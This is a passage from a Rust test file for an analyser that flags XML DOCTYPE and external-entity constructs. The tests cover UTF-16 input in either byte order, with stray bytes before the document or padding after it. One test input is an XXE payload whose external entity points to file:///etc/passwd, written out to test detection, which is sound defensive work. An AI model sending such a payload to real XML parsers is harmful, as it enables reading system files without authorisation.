            "{:?}: {}",
            String::from_utf8_lossy(value),
            describe(&report)
        );
    }
}

/// A UTF-16 document is read aligned on its first `<`, in either byte order,
/// whatever bytes are in front of it or behind.
#[test]
fn utf16_documents_are_read_wherever_they_lie() {
    let doc = "<?xml version=\"1.0\"?><!DOCTYPE x [<!ENTITY a SYSTEM \"file:///etc/passwd\">]>\
               <x>&a;</x>";
    let le: Vec<u8> = doc.encode_utf16().flat_map(u16::to_le_bytes).collect();
    let be: Vec<u8> = doc.encode_utf16().flat_map(u16::to_be_bytes).collect();
    for (order, document) in [("le", le), ("be", be)] {
        for (what, value) in [
            ("alone", document.clone()),
            ("behind three bytes", [&b"abc"[..], &document].concat()),
            ("before 4 KiB", [&document[..], &[b'a'; 4096]].concat()),
        ] {
            let finding = analyser(Language::Xml).detect(&value);
            assert_eq!(
                finding.map(|f| f.construct),
                Some("xml.xxe_external_entity"),
                "{order} {what}"
            );
        }
    }
}

/// `<!` that declares nothing hides nothing behind a quote.
#[test]
fn a_broken_declaration_hides_no_doctype() {
    let value = b"{\"<! x \"<!DOCTYPE x [<!ENTITY a \"b\">]><x/>\"}";
    let finding = analyser(Language::Xml).detect(value);
    assert_eq!(
        finding.map(|f| f.construct),
        Some("xml.doctype_internal_subset")
    );
}

/// Aligned on an odd byte, a UTF-16 reading keeps the unpaired first byte, so
/// bytes in front of a value only ever add to what is read.
#[test]
fn a_utf16_reading_keeps_the_unpaired_first_byte() {
    let rest: Vec<u8> = "!DOCTYPE x [<!ENTITY a \"b\">]><x/>"
        .encode_utf16()
        .flat_map(u16::to_le_bytes)
        .collect();
    let value = [&b"<"[..], &rest].concat();
    let finding = analyser(Language::Xml).detect(&value);
    assert_eq!(
        finding.map(|f| f.construct),
        Some("xml.doctype_internal_subset")
    );
}
